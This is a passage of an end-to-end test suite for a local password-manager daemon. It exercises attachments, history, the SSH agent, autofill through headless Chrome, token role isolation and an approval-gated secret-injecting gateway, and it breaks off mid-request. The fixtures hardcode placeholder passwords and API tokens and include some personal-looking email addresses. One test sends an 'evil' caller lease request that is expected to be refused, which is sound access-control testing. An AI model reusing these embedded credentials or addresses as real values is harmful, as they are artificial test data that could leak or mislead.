  await scenario('Attachments CRUD, full history inspect/restore & opt-in SSH Agent policy', async () => {
    const createResp = await fetch(`${daemonUrl}/v1/entries`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        group_name: '日常网站',
        title: 'Cert Ops V1',
        username: 'ops-v1',
        password: 'pw-v1-secret',
        notes: 'v1 full notes text',
        tags: ['cert', 'v1'],
        custom_fields: { Cluster: 'prod-a' }
      })
    });
    assert.equal(createResp.status, 200);
    const created = await createResp.json();
    const eid = created.uuid;

    const srcFile = path.join(tmpDir, 'ca-cert.pem');
    const srcContent = Buffer.from('-----BEGIN CERTIFICATE-----\nWIREPASS-E2E\n-----END CERTIFICATE-----\n');
    fs.writeFileSync(srcFile, srcContent);

    const added = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'attachment',
      'add',
      eid,
      srcFile
    ]);
    assert.equal(added.attachments.length, 1);
    assert.equal(added.attachments[0].name, 'ca-cert.pem');

    const attList = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'attachment',
      'list',
      eid
    ]);
    assert.equal(attList.length, 1);

    const savedOut = path.join(tmpDir, 'exported-ca.pem');
    const saveRes = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'attachment',
      'save',
      eid,
      'ca-cert.pem',
      '--out',
      savedOut
    ]);
    assert.equal(saveRes.bytes, srcContent.length);
    assert.equal(Buffer.compare(fs.readFileSync(savedOut), srcContent), 0);

    const updResp = await fetch(`${daemonUrl}/v1/entries/${eid}`, {
      method: 'PUT',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        title: 'Cert Ops V2',
        username: 'ops-v2',
        password: 'pw-v2-secret',
        notes: 'v2 updated notes',
        tags: ['v2'],
        custom_fields: { Cluster: 'prod-b' }
      })
    });
    assert.equal(updResp.status, 200);

    const rmRes = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'attachment',
      'remove',
      eid,
      'ca-cert.pem'
    ]);
    assert.equal(rmRes.attachments.length, 0);

    const histList = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'history',
      'list',
      eid
    ]);
    const snap = histList.find(
      (h) => h.title === 'Cert Ops V1' && h.notes === 'v1 full notes text' && h.attachments.length === 1
    );
    assert.ok(snap, 'History must retain complete fields and attachments');
    assert.equal(snap.username, 'ops-v1');
    assert.equal(snap.custom_fields.Cluster, 'prod-a');

    const histAttResp = await fetch(
      `${daemonUrl}/v1/entries/${eid}/history/${snap.index}/attachment?name=${encodeURIComponent('ca-cert.pem')}`,
      { headers: { Authorization: `Bearer ${bearerToken}` } }
    );
    assert.equal(histAttResp.status, 200);
    const histAttJson = await histAttResp.json();
    assert.equal(Buffer.compare(Buffer.from(histAttJson.data_b64, 'base64'), srcContent), 0);

    const restored = await runCli([
      '--daemon',
      daemonUrl,
      '--token-file',
      tokenFile,
      'history',
      'restore',
      eid,
      String(snap.index)
    ]);
    assert.equal(restored.title, 'Cert Ops V1');
    assert.equal(restored.username, 'ops-v1');
    assert.equal(restored.notes, 'v1 full notes text');
    assert.equal(restored.custom_fields.Cluster, 'prod-a');
    assert.equal(restored.attachments.length, 1);
    assert.equal(restored.attachments[0].name, 'ca-cert.pem');

    if (process.platform !== 'win32') {
      const optKeyPath = path.join(tmpDir, 'optin_ed25519');
      await execFileAsync('ssh-keygen', ['-t', 'ed25519', '-N', '', '-C', 'optin-ssh', '-f', optKeyPath]);
      const optEntryResp = await fetch(`${daemonUrl}/v1/entries`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${bearerToken}`
        },
        body: JSON.stringify({ group_name: '日常网站', title: 'OptIn SSH Key' })
      });
      const optEntry = await optEntryResp.json();
      const optAdded = await runCli([
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'attachment',
        'add',
        optEntry.uuid,
        optKeyPath
      ]);
      assert.equal(optAdded.ssh_private_key_present, true);
      assert.equal(optAdded.ssh_policy.allowed, false);
      assert.equal(optAdded.ssh_loaded, false);

      const loadedManual = await runCli([
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'ssh',
        'load',
        optEntry.uuid
      ]);
      assert.equal(loadedManual.ssh_loaded, true);

      const loadedList = await runCli([
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'ssh',
        'list'
      ]);
      assert.ok(loadedList.some((item) => item.uuid === optEntry.uuid));

      const unloaded = await runCli([
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'ssh',
        'unload',
        optEntry.uuid
      ]);
      assert.equal(unloaded.ssh_loaded, false);
    }

    return {
      attachmentsVerified: true,
      fullHistoryInspectAndRestoreVerified: true,
      optInSshAgentVerified: true
    };
  });

  await scenario('BioKey SDK daemon HTTP API validation & serial error handling', async () => {
    const emptyPortResp = await fetch(`${daemonUrl}/v1/bio/biokey/probe`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({ port_path: '' })
    });
    assert.equal(emptyPortResp.status, 400);

    const missingPortResp = await fetch(`${daemonUrl}/v1/bio/biokey/probe`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({ port_path: '/dev/cu.wirepass-nonexistent-biokey', baud_rate: 57600 })
    });
    assert.equal(missingPortResp.status, 502);

    const unknownSlotResp = await fetch(`${daemonUrl}/v1/bio/biokey/unlock`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({ slot_id: 'biokey-unregistered-slot', mode: 'cdc' })
    });
    assert.equal(unknownSlotResp.status, 400);

    const hidStatusResp = await fetch(`${daemonUrl}/v1/bio/biokey/hid/status`, {
      headers: { Authorization: `Bearer ${bearerToken}` }
    });
    assert.equal(hidStatusResp.status, 200);
    const hidStatusJson = await hidStatusResp.json();
    assert.equal(typeof hidStatusJson.live.active, 'boolean');
    assert.ok(Array.isArray(hidStatusJson.endpoints));

    const hidMissingResp = await fetch(`${daemonUrl}/v1/bio/biokey/hid/identify`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({ serial: 'NONEXISTENT-BIOKEY-HID-SERIAL', timeout_secs: 3 })
    });
    assert.equal(hidMissingResp.status, 404);

    const hidUnlockMissingResp = await fetch(`${daemonUrl}/v1/bio/biokey/unlock`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${bearerToken}`
      },
      body: JSON.stringify({
        slot_id: 'biokey-hid:NONEXISTENT-BIOKEY-HID-SERIAL',
        mode: 'hid',
        hid_serial: 'NONEXISTENT-BIOKEY-HID-SERIAL'
      })
    });
    assert.equal(hidUnlockMissingResp.status, 404);

    return {
      emptyPortRejected: 400,
      missingSerialHandled: 502,
      unknownSlotRejected: 400,
      hidStatusOk: 200,
      hidMissingRejected: 404
    };
  });

  await scenario('Browser extension inline autofill, deterministic ID & NMH trailing browser args', async () => {
    const chromeExtDir = path.join(ROOT, 'apps', 'browser-extension', 'dist', 'chrome');
    const chromeManifest = JSON.parse(
      fs.readFileSync(path.join(chromeExtDir, 'manifest.json'), 'utf8')
    );
    assert.ok(typeof chromeManifest.key === 'string' && chromeManifest.key.length > 100);
    assert.ok(fs.existsSync(path.join(chromeExtDir, 'icon-128.png')));

    const nmhTrailingRes = await runProcessWithStdin(
      CLI_BIN,
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'nmh',
        'chrome-extension://ebfhgagjkfgagmlbeljhnemameiddeof/'
      ],
      encodeNativeMsg({ op: 'query_origin', origin: 'https://github.com' })
    );
    assert.equal(nmhTrailingRes.code, 0, nmhTrailingRes.stderr);
    const trailingMsgs = decodeNativeMsgs(nmhTrailingRes.stdout);
    assert.equal(trailingMsgs[0].status, 'origin_matches');
    assert.equal(trailingMsgs[0].candidates[0].username, 'jason');
    assert.equal(trailingMsgs[0].candidates[0].has_totp, true);

    const nmhUnlockRes = await runProcessWithStdin(
      CLI_BIN,
      [
        '--daemon',
        daemonUrl,
        '--token-file',
        tokenFile,
        'nmh',
        'chrome-extension://ebfhgagjkfgagmlbeljhnemameiddeof/'
      ],
      encodeNativeMsg({ op: 'request_unlock' })
    );
    assert.equal(nmhUnlockRes.code, 0, nmhUnlockRes.stderr);
    const unlockMsgs = decodeNativeMsgs(nmhUnlockRes.stdout);
    assert.equal(unlockMsgs[0].status, 'unlock_requested');
    assert.equal(unlockMsgs[0].state, 'warm');

    const chromePath = '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome';
    let headlessVerified = false;
    let cdpClosedShadowClickVerified = false;
    if (fs.existsSync(chromePath)) {
      const contentJs = fs.readFileSync(path.join(chromeExtDir, 'content.js'), 'utf8');
      const testPort = await findFreePort();
      const loginServer = http.createServer((req, res) => {
        if (req.url === '/content.js') {
          res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
          res.end(contentJs);
          return;
        }
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html><html><body style="margin:0;height:100vh;">
          <div id="spa-login">
            <input id="u" type="text" placeholder="输入邮箱" style="position:fixed;left:40px;top:40px;width:300px;height:40px;box-sizing:border-box;" />
            <input id="p" type="password" placeholder="输入密码" style="position:fixed;left:40px;top:96px;width:300px;height:40px;box-sizing:border-box;" />
          </div>
          <script>
            window.__vaultLocked = true;
            window.__multiMode = false;
            window.__messages = [];
            window.__events = { uInput: 0, uChange: 0, pInput: 0, pChange: 0 };
            document.getElementById('u').addEventListener('input', () => { window.__events.uInput += 1; });
            document.getElementById('u').addEventListener('change', () => { window.__events.uChange += 1; });
            document.getElementById('p').addEventListener('input', () => { window.__events.pInput += 1; });
            document.getElementById('p').addEventListener('change', () => { window.__events.pChange += 1; });
            window.chrome = {
              runtime: {
                lastError: null,
                sendMessage(msg, cb) {
                  window.__messages.push(msg);
                  if (msg.type === 'inline_query') {
                    if (window.__vaultLocked) {
                      cb && cb({
                        status: 'locked',
                        vault_state: 'locked',
                        unlock_requested: Boolean(msg.promptUnlock),
                        candidates: []
                      });
                    } else {
                      const candidates = [
                        {
                          entry_id: 'entry-wd-1',
                          title: 'WestData',
                          username: 'chenj65535@gmail.com',
                          has_totp: false,
                          requires_biometric: false
                        }
                      ];
                      if (window.__multiMode) {
                        candidates.push({
                          entry_id: 'entry-wd-2',
                          title: 'westdata (jounkshen)',
                          username: 'jounkshen@hotmail.com',
                          has_totp: false,
                          requires_biometric: false
                        });
                      }
                      cb && cb({
                        status: 'origin_matches',
                        vault_state: 'warm',
                        candidates
                      });
                    }
                    return;
                  }
                  if (msg.type === 'inline_unlock') {
                    cb && cb({ status: 'unlock_requested', state: window.__vaultLocked ? 'locked' : 'warm' });
                    return;
                  }
                  if (msg.type === 'inline_fill' && msg.entryId === 'entry-wd-1') {
                    cb && cb({
                      status: 'fill_credential',
                      username: 'chenj65535@gmail.com',
                      password: 'filled-secret-value'
                    });
                    return;
                  }
                  cb && cb({ status: 'error', message: 'unexpected' });
                },
                onMessage: { addListener() {} }
              }
            };
          </script>
          <script src="/content.js"></script>
        </body></html>`);
      });
      await new Promise((resolve) => loginServer.listen(testPort, '127.0.0.1', resolve));
      const cdpPort = await findFreePort();
      const cdpUserDir = fs.mkdtempSync(path.join(os.tmpdir(), 'wirepass-cdp-'));
      const chromeProc = spawn(
        chromePath,
        [
          '--headless=new',
          '--disable-gpu',
          '--no-first-run',
          '--no-default-browser-check',
          '--window-size=900,700',
          `--user-data-dir=${cdpUserDir}`,
          `--remote-debugging-port=${cdpPort}`,
          `http://127.0.0.1:${testPort}/login`
        ],
        { stdio: 'ignore' }
      );
      try {
        const waitMs = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
        let wsUrl = null;
        for (let i = 0; i < 40; i += 1) {
          await waitMs(150);
          try {
            const listRes = await fetch(`http://127.0.0.1:${cdpPort}/json/list`);
            const targets = await listRes.json();
            const page = targets.find((t) => t.type === 'page' && t.webSocketDebuggerUrl);
            if (page) {
              wsUrl = page.webSocketDebuggerUrl;
              break;
            }
          } catch {
            continue;
          }
        }
        assert.ok(wsUrl, 'CDP debugger page target must be reachable');

        const ws = new WebSocket(wsUrl);
        await new Promise((resolve, reject) => {
          ws.addEventListener('open', resolve, { once: true });
          ws.addEventListener('error', reject, { once: true });
        });
        let cdpSeq = 0;
        const cdpCall = (method, params = {}) =>
          new Promise((resolve, reject) => {
            cdpSeq += 1;
            const id = cdpSeq;
            const onMsg = (ev) => {
              const data = JSON.parse(String(ev.data));
              if (data.id === id) {
                ws.removeEventListener('message', onMsg);
                if (data.error) {
                  reject(new Error(data.error.message));
                } else {
                  resolve(data.result);
                }
              }
            };
            ws.addEventListener('message', onMsg);
            ws.send(JSON.stringify({ id, method, params }));
          });
        const evalExpr = async (expression) => {
          const out = await cdpCall('Runtime.evaluate', {
            expression,
            returnByValue: true,
            awaitPromise: true
          });
          return out.result?.value;
        };
        const trustedClick = async (x, y) => {
          await cdpCall('Input.dispatchMouseEvent', {
            type: 'mouseMoved',
            x,
            y
          });
          await cdpCall('Input.dispatchMouseEvent', {
            type: 'mousePressed',
            x,
            y,
            button: 'left',
            clickCount: 1
          });
          await cdpCall('Input.dispatchMouseEvent', {
            type: 'mouseReleased',
            x,
            y,
            button: 'left',
            clickCount: 1
          });
        };

        const findShadowNodeId = (node, className) => {
          const attrs = node.attributes || [];
          for (let i = 0; i < attrs.length; i += 2) {
            if (attrs[i] === 'class' && String(attrs[i + 1]).split(/\s+/).includes(className)) {
              return node.nodeId;
            }
          }
          for (const sr of node.shadowRoots || []) {
            const hit = findShadowNodeId(sr, className);
            if (hit) {
              return hit;
            }
          }
          for (const child of node.children || []) {
            const hit = findShadowNodeId(child, className);
            if (hit) {
              return hit;
            }
          }
          return null;
        };
        const getClosedShadowCenter = async (className) => {
          const doc = await cdpCall('DOM.getDocument', { depth: -1, pierce: true });
          const nodeId = findShadowNodeId(doc.root, className);
          assert.ok(nodeId, `expected Closed Shadow DOM element .${className}`);
          const box = await cdpCall('DOM.getBoxModel', { nodeId });
          const q = box.model.border;
          return {
            x: (q[0] + q[2] + q[4] + q[6]) / 4,
            y: (q[1] + q[3] + q[5] + q[7]) / 4
          };
        };

        await waitMs(350);
        const closedOk = await evalExpr(
          "(() => { const h = document.getElementById('wirepass-autofill-host'); return Boolean(h && h.shadowRoot === null); })()"
        );
        assert.equal(closedOk, true, 'Shadow DOM must be closed to page JS');

        const triggerPt = await getClosedShadowCenter('wp-trigger');
        await trustedClick(triggerPt.x, triggerPt.y);
        await waitMs(200);
        const afterLockedClick = await evalExpr('window.__messages');
        assert.ok(
          afterLockedClick.some((m) => m.type === 'inline_query' && m.promptUnlock === true),
          'clicking shield while locked must prompt desktop unlock'
        );

        const unlockPt = await getClosedShadowCenter('wp-unlock');
        await trustedClick(unlockPt.x, unlockPt.y);
        await waitMs(200);
        const afterUnlockBtnClick = await evalExpr('window.__messages');
        assert.ok(
          afterUnlockBtnClick.some((m) => m.type === 'inline_unlock'),
          'clicking Unlock WirePass inside Closed Shadow DOM must fire inline_unlock'
        );

        await evalExpr("(() => { window.__vaultLocked = false; window.dispatchEvent(new Event('focus')); })()");
        await waitMs(450);
        const autoFillResult = await evalExpr(`({
          u: document.getElementById('u').value,
          p: document.getElementById('p').value,
          events: window.__events,
          fillCalls: window.__messages.filter((m) => m.type === 'inline_fill').length
        })`);
        assert.equal(autoFillResult.fillCalls, 1, 'single-match unlock must automatically continue filling');
        assert.equal(autoFillResult.u, 'chenj65535@gmail.com', 'email input must auto-fill after unlock');
        assert.equal(autoFillResult.p, 'filled-secret-value', 'password input must auto-fill after unlock');
        assert.ok(autoFillResult.events.uInput >= 1 && autoFillResult.events.uChange >= 1);
        assert.ok(autoFillResult.events.pInput >= 1 && autoFillResult.events.pChange >= 1);

        await evalExpr("(() => { window.__multiMode = false; document.getElementById('u').value = ''; document.getElementById('p').value = ''; })()");
        await trustedClick(triggerPt.x, triggerPt.y);
        await waitMs(200);
        const directSingleFill = await evalExpr(`({
          u: document.getElementById('u').value,
          p: document.getElementById('p').value,
          fillCalls: window.__messages.filter((m) => m.type === 'inline_fill').length
        })`);
        assert.equal(directSingleFill.fillCalls, 2, 'single-match unlocked shield click must auto-fill without chooser');
        assert.equal(directSingleFill.u, 'chenj65535@gmail.com');
        assert.equal(directSingleFill.p, 'filled-secret-value');

        await evalExpr("(() => { window.__multiMode = true; document.getElementById('u').value = ''; document.getElementById('p').value = ''; })()");
        await trustedClick(triggerPt.x, triggerPt.y);
        await waitMs(200);
        const fillPt = await getClosedShadowCenter('wp-item');
        await trustedClick(fillPt.x, fillPt.y);
        await waitMs(250);
        const manualFillResult = await evalExpr(`({
          u: document.getElementById('u').value,
          p: document.getElementById('p').value,
          fillCalls: window.__messages.filter((m) => m.type === 'inline_fill').length
        })`);
        assert.equal(manualFillResult.fillCalls, 3, 'clicking Fill inside Closed Shadow DOM must send inline_fill');
        assert.equal(manualFillResult.u, 'chenj65535@gmail.com', 'email input must be autofilled on click');
        assert.equal(manualFillResult.p, 'filled-secret-value', 'password input must be autofilled on click');

        await trustedClick(triggerPt.x, triggerPt.y);
        await waitMs(150);
        await trustedClick(600, 300);
        await waitMs(150);
        await trustedClick(fillPt.x, fillPt.y);
        await waitMs(150);
        const fillCallsAfterOutsideClick = await evalExpr(
          "window.__messages.filter((m) => m.type === 'inline_fill').length"
        );
        assert.equal(
          fillCallsAfterOutsideClick,
          3,
          'clicking outside overlay must close popover so subsequent clicks do not fill'
        );

        ws.close();
        headlessVerified = true;
        cdpClosedShadowClickVerified = true;
      } finally {
        chromeProc.kill('SIGKILL');
        fs.rmSync(cdpUserDir, { recursive: true, force: true });
        loginServer.closeAllConnections?.();
        loginServer.close();
      }
    }

    return {
      deterministicChromeKeyVerified: true,
      nmhTrailingArgsVerified: true,
      nmhRequestUnlockVerified: true,
      headlessInlineOverlayAndFillVerified: headlessVerified,
      cdpClosedShadowClickVerified
    };
  });

  await scenario('iOS AutoFill Extension & Android AutofillService wiring and zero-INTERNET check', async () => {
    const iosExtPlist = fs.readFileSync(
      path.join(ROOT, 'apps', 'mobile', 'ios', 'AutoFillExtension', 'Info.plist'),
      'utf8'
    );
    assert.ok(
      iosExtPlist.includes('com.apple.authentication-services-credential-provider-ui'),
      'iOS AutoFill extension point must be declared'
    );
    const iosPbx = fs.readFileSync(
      path.join(ROOT, 'apps', 'mobile', 'ios', 'WirePass.xcodeproj', 'project.pbxproj'),
      'utf8'
    );
    assert.ok(iosPbx.includes('WirePassAutoFill.appex'), 'Xcode project must embed WirePassAutoFill.appex');
    assert.ok(
      fs.existsSync(
        path.join(ROOT, 'apps', 'mobile', 'ios', 'AutoFillExtension', 'CredentialProviderViewController.swift')
      )
    );

    const androidManifest = fs.readFileSync(
      path.join(ROOT, 'apps', 'mobile', 'android', 'app', 'src', 'main', 'AndroidManifest.xml'),
      'utf8'
    );
    assert.ok(androidManifest.includes('WirePassAutofillService'));
    assert.ok(androidManifest.includes('AutofillAuthActivity'));
    assert.ok(androidManifest.includes('android.autofill'));
    assert.ok(!androidManifest.includes('android.permission.INTERNET'), 'offline Android manifest must never declare INTERNET');
    assert.ok(
      fs.existsSync(
        path.join(ROOT, 'apps', 'mobile', 'android', 'app', 'src', 'main', 'res', 'xml', 'autofill_service.xml')
      )
    );
    return {
      iosAutoFillExtensionVerified: true,
      androidAutofillServiceAndAuthVerified: true
    };
  });

  await scenario('P0 role isolation: admin_token vs restricted cli_token and server-side AI directory', async () => {
    const isoPort = await findFreePort();
    const isoUrl = `http://127.0.0.1:${isoPort}`;
    const isoCliTokFile = path.join(tmpDir, 'iso-cli.token');
    const isoAdminTokFile = path.join(tmpDir, 'iso-admin.token');
    const isoDaemon = spawn(
      DAEMON_BIN,
      [
        '--db',
        dbPath,
        '--keyfile',
        keyfilePath,
        '--bind',
        `127.0.0.1:${isoPort}`,
        '--token-file',
        isoCliTokFile,
        '--admin-token-file',
        isoAdminTokFile,
        '--hitl',
        'auto-approve'
      ],
      { cwd: ROOT, stdio: ['ignore', 'pipe', 'pipe'] }
    );
    try {
      const cliTok = await waitForFile(isoCliTokFile);
      const adminTok = await waitForFile(isoAdminTokFile);
      assert.notEqual(cliTok, adminTok, 'admin and cli tokens must be distinct');
      await waitForDaemon(isoUrl, cliTok);

      await runCli(
        [
          '--daemon',
          isoUrl,
          '--token-file',
          isoCliTokFile,
          'unlock',
          '--password-env',
          'WP_ISO_PW'
        ],
        { WP_ISO_PW: MASTER_PW }
      );

      for (const [method, endpoint, body] of [
        ['GET', '/v1/entries', null],
        ['GET', `/v1/entries/${githubEntryUuid}`, null],
        ['GET', '/v1/audit', null],
        ['POST', '/v1/cli/leases', { caller: 'evil', allowed_entries: ['GitHub Web'], ttl_secs: 60, max_uses: 5 }]
      ]) {
        const r = await fetch(`${isoUrl}${endpoint}`, {
          method,
          headers: {
            Authorization: `Bearer ${cliTok}`,
            ...(body ? { 'Content-Type': 'application/json' } : {})
          },
          body: body ? JSON.stringify(body) : undefined
        });
        assert.equal(r.status, 403, `cli_token must receive 403 Forbidden on ${method} ${endpoint}`);
      }

      const cliListResp = await fetch(`${isoUrl}/v1/cli/entries?ai_only=false`, {
        headers: { Authorization: `Bearer ${cliTok}` }
      });
      assert.equal(cliListResp.status, 200);
      const cliList = await cliListResp.json();
      assert.ok(cliList.length >= 1, 'cli_token must still see AI-enabled entries');
      assert.ok(
        cliList.every((e) => e.title !== 'GitHub Web' && !e.match_snippet),
        'server must enforce ai_only and strip match_snippet for cli_token even when ai_only=false'
      );

      const adminEntryResp = await fetch(`${isoUrl}/v1/entries/${githubEntryUuid}`, {
        headers: { Authorization: `Bearer ${adminTok}` }
      });
      assert.equal(adminEntryResp.status, 200, 'admin_token must retain full entry access');
      const adminEntry = await adminEntryResp.json();
      assert.equal(adminEntry.password, 'daily-web-password-456');

      return {
        distinctTokensVerified: true,
        cliBlockedOnAdminRoutes: true,
        serverEnforcedAiOnlyDirectory: true
      };
    } finally {
      isoDaemon.kill('SIGTERM');
    }
  });

  await scenario('P1/P2 async approval queue, SDK gateway & Ed25519 LAN mobile approver', async () => {
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const gwReceivedAuth = [];
    const gwApiPort = await findFreePort();
    const gwApiUrl = `http://127.0.0.1:${gwApiPort}`;
    const gwApiServer = http.createServer((req, res) => {
      gwReceivedAuth.push(`${req.method} ${req.url} ${req.headers.authorization ?? ''}`);
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true, path: req.url }));
    });
    await new Promise((resolve) => gwApiServer.listen(gwApiPort, '127.0.0.1', resolve));

    const qPort = await findFreePort();
    const lanPort = await findFreePort();
    const qUrl = `http://127.0.0.1:${qPort}`;
    const qCliTokFile = path.join(tmpDir, 'queue-cli.token');
    const qAdminTokFile = path.join(tmpDir, 'queue-admin.token');
    const qDaemon = spawn(
      DAEMON_BIN,
      [
        '--db',
        dbPath,
        '--keyfile',
        keyfilePath,
        '--bind',
        `127.0.0.1:${qPort}`,
        '--token-file',
        qCliTokFile,
        '--admin-token-file',
        qAdminTokFile,
        '--hitl',
        'queue'
      ],
      { cwd: ROOT, stdio: ['ignore', 'pipe', 'pipe'] }
    );
    try {
      const cliTok = await waitForFile(qCliTokFile);
      const adminTok = await waitForFile(qAdminTokFile);
      await waitForDaemon(qUrl, cliTok);

      await runCli(
        [
          '--daemon',
          qUrl,
          '--token-file',
          qCliTokFile,
          'unlock',
          '--password-env',
          'WP_Q_PW'
        ],
        { WP_Q_PW: MASTER_PW }
      );

      const targetEntry = await runCli(
        [
          '--daemon',
          qUrl,
          '--token-file',
          qAdminTokFile,
          'add',
          '--group',
          'AI 凭证',
          '--title',
          'Gateway Mock API',
          '--username',
          'gw-bot',
          '--password-env',
          'GW_API_SECRET',
          '--url',
          gwApiUrl,
          '--ai-proxy',
          '--allowed-host',
          '127.0.0.1',
          '--inject-header',
          'Authorization: Bearer {{secret}}'
        ],
        { GW_API_SECRET: 'gw_secret_token_987654' }
      );
      assert.ok(targetEntry.uuid, 'must create gateway mock API entry');

      const pendingProxyPromise = fetch(`${qUrl}/v1/cli/proxy`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${cliTok}`,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          caller: 'codex-e2e',
          entry: targetEntry.uuid,
          method: 'GET',
          url: `${gwApiUrl}/v1/models`,
          headers: []
        })
      });

      let pendingList = [];
      for (let i = 0; i < 40; i += 1) {
        const r = await fetch(`${qUrl}/v1/approvals/pending`, {
          headers: { Authorization: `Bearer ${adminTok}` }
        });
        pendingList = await r.json();
        if (pendingList.length > 0) {
          break;
        }
        await sleep(50);
      }
      assert.equal(pendingList.length, 1, 'async approval queue must expose pending request without deadlocking');
      const reqItem = pendingList[0];

      const decideResp = await fetch(`${qUrl}/v1/approvals/${reqItem.request_id}/decide`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${adminTok}`,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          decision: 'approve_lease',
          version: reqItem.version,
          challenge_nonce: reqItem.challenge_nonce,
          ttl_secs: 300,
          max_uses: 3,
          allowed_methods: ['GET'],
          allowed_path_prefixes: ['/v1/models'],
          approver_device: 'desktop'
        })
      });
      assert.equal(decideResp.status, 200);

      const proxyResp = await pendingProxyPromise;
      assert.equal(proxyResp.status, 200);
      const proxyJson = await proxyResp.json();
      assert.equal(proxyJson.status, 200);

      const leasesResp = await fetch(`${qUrl}/v1/cli/leases`, {
        headers: { Authorization: `Bearer ${adminTok}` }
      });
      const activeLeases = await leasesResp.json();
      assert.equal(activeLeases.length, 1);
      const leaseId = activeLeases[0].lease_id;

      const mintResp = await fetch(`${qUrl}/v1/gateway/tokens`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${adminTok}`,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({ lease_id: leaseId })
      });
      assert.equal(mintResp.status, 200);
      const minted = await mintResp.json();
      assert.ok(minted.gateway_token.startsWith('wpgw_'));

      const gwDenied = await fetch(`${qUrl}/v1/gw/${targetEntry.uuid}/v1/models`, {
        method: 'DELETE',
        headers: { Authorization: `Bearer ${minted.gateway_token}` }
      });
      assert.equal(gwDenied.status, 403, 'SDK gateway must enforce lease allowed_methods');

      const gwOk = await fetch(`${qUrl}/v1/gw/${targetEntry.uuid}/v1/models`, {
        method: 'GET',
        headers: { Authorization: `Bearer ${minted.gateway_token}` }
      });
      assert.equal(gwOk.status, 200, 'SDK gateway must forward approved request with injected secret');
      assert.ok(
        gwReceivedAuth.some((h) => h === 'GET /v1/models Bearer gw_secret_token_987654'),
        'SDK gateway must inject real secret header to upstream'
      );

      const lanEnableResp = await fetch(`${qUrl}/v1/lan-approver/enable`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${adminTok}`,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({ port: lanPort })
      });
      assert.equal(lanEnableResp.status, 200);

      const pairStartResp = await fetch(`${qUrl}/v1/lan-approver/pair/start`, {
        method: 'POST',
        headers: { Authorization: `Bearer ${adminTok}` }
      });
      assert.equal(pairStartResp.status, 200);
      const pairInfo = await pairStartResp.json();
      assert.ok(pairInfo.qr_svg.includes('<svg'), 'LAN pairing must produce SVG QR code');

      const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
      const spki = publicKey.export({ type: 'spki', format: 'der' });
      const rawPubB64 = spki.subarray(spki.length - 32).toString('base64');

      const lanBase = `http://127.0.0.1:${lanPort}`;
      const pairCompleteResp = await fetch(`${lanBase}/lan/v1/pair/complete`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          pair_id: pairInfo.pair_id,
          pair_code: pairInfo.pair_code,
          device_name: 'Pixel 8 E2E',
          device_pub_key_b64: rawPubB64
        })
      });
      assert.equal(pairCompleteResp.status, 200);
      const pairedDev = await pairCompleteResp.json();

      const pendingProxy2 = fetch(`${qUrl}/v1/cli/proxy`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${cliTok}`,
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          caller: 'mobile-approved-task',
          entry: targetEntry.uuid,
          method: 'GET',
          url: `${gwApiUrl}/v1/models`,
          headers: []
        })
      });

      let lanPending = [];
      for (let i = 0; i < 40; i += 1) {
        const ts = Math.floor(Date.now() / 1000);
        const pollSig = crypto
          .sign(null, Buffer.from(`GET\n/lan/v1/pending\n${ts}`), privateKey)
          .toString('base64');
        const r = await fetch(`${lanBase}/lan/v1/pending`, {
          headers: {
            'X-WP-Device': pairedDev.device_id,
            'X-WP-Timestamp': String(ts),
            'X-WP-Signature': pollSig
          }
        });
        assert.equal(r.status, 200);
        lanPending = await r.json();
        if (lanPending.length > 0) {
          break;
        }
        await sleep(50);
      }
      assert.equal(lanPending.length, 1);
      const lanItem = lanPending[0];
      const decCanon = [
        'decide',
        lanItem.request_id,
        String(lanItem.version),
        lanItem.challenge_nonce,
        'approve_once',
        '',
        '',
        '',
        ''
      ].join('\n');
      const decSig = crypto.sign(null, Buffer.from(decCanon), privateKey).toString('base64');
      const lanDecideResp = await fetch(`${lanBase}/lan/v1/approvals/${lanItem.request_id}/decide`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
